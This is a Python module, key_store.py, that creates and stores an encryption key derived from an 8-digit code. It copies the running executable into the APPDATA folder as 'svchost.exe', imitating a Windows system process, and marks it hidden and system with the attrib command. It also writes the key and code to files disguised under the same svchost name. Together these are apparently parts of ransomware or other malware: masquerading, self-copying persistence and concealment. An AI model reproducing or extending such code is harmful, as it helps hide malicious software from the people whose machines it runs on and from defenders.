# key_store.py
import os
import sys
import hashlib
import secrets
import shutil
import subprocess
from config import APPDATA

KEY_EXE = os.path.join(APPDATA, "svchost.exe")
KEY_DATA = os.path.join(APPDATA, "svchost.dat")
CODE_FILE = os.path.join(APPDATA, "svchost.code")


def _generate_code() -> str:
    return "".join(secrets.choice("0123456789") for _ in range(8))


def ensure_key():
    os.makedirs(APPDATA, exist_ok=True)

    if os.path.exists(KEY_DATA) and os.path.exists(CODE_FILE) and os.path.exists(KEY_EXE):
        try:
            code = open(CODE_FILE, "r", encoding="utf-8").read().strip()
            key = open(KEY_DATA, "rb").read()[:32]
            if code and len(key) == 32:
                return {"code": code, "key": key, "exe": KEY_EXE}
        except Exception:
            pass

    code = _generate_code()
    key = hashlib.sha256(code.encode()).digest()

    try:
        src = sys.executable
        if os.path.abspath(src) != os.path.abspath(KEY_EXE):
            shutil.copy2(src, KEY_EXE)
        subprocess.run(["attrib", "+h", "+s", KEY_EXE],
                       stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except Exception:
        pass

    with open(KEY_DATA, "wb") as f:
        f.write(key + secrets.token_bytes(32))
    with open(CODE_FILE, "w", encoding="utf-8") as f:
        f.write(code)

    return {"code": code, "key": key, "exe": KEY_EXE}


def get_code() -> str:
    try:
        return open(CODE_FILE, "r", encoding="utf-8").read().strip()
    except Exception:
        return ""


def get_key() -> bytes:
    try:
        return open(KEY_DATA, "rb").read()[:32]
    except Exception:
        return b""
